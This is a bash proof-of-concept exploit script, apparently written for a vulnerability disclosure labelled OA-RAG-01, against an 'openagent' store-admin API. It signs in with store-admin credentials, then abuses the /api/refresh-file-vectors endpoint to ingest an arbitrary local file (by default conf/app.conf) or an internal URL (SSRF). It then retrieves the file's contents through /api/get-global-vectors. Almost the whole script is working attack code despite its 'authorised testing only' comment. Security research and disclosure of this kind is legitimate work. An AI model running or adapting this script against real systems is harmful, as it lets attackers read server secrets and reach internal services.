#!/usr/bin/env bash
# PoC for OA-RAG-01 — openagent store-admin arbitrary file read / SSRF.
# Authorised testing only: run against instances you own or have permission to test.
#
# Usage:
#   ./refresh_file_vectors.sh <base-url> <session-cookie-file> [file-url]
#
#   base-url        e.g. http://127.0.0.1:14000
#   session-cookie  file containing the store-admin session cookie (see below)
#   file-url        local path (default: conf/app.conf) or http(s) URL for SSRF
#
# Obtain a store-admin session first (Casdoor type "chat-admin" or tag 教师/家长):
#   curl -c cookies.txt -X POST "$BASE/api/signin" \
#     -H 'Content-Type: application/json' \
#     -d '{"username":"<store-admin>","password":"<password>"}'
set -euo pipefail

BASE="${1:?usage: $0 <base-url> <cookie-file> [file-url]}"
COOKIES="${2:?usage: $0 <base-url> <cookie-file> [file-url]}"
TARGET_URL="${3:-conf/app.conf}"
NAME="poc-$(date +%s).md"

echo "[*] POST /api/refresh-file-vectors  url=$TARGET_URL"
curl -sS -b "$COOKIES" -X POST "$BASE/api/refresh-file-vectors" \
  -H 'Content-Type: application/json' \
  -d "{\"owner\":\"admin\",\"store\":\"store-built-in\",\"name\":\"$NAME\",\"url\":\"$TARGET_URL\"}"
echo

echo "[*] GET /api/get-global-vectors — look for file=\"$NAME\" (objectKey strips nothing here; file key is the name minus store_ prefix)"
curl -sS -b "$COOKIES" "$BASE/api/get-global-vectors" | python3 -c '
import json,sys
data=json.load(sys.stdin)
vecs=data.get("data") or []
for v in vecs:
    if isinstance(v,dict) and ("poc-" in str(v.get("file","")) or "probe" in str(v.get("file",""))):
        print("FILE:", v.get("file"), "STORE:", v.get("store"))
        print("TEXT:", (v.get("text") or "")[:2000])
' || true
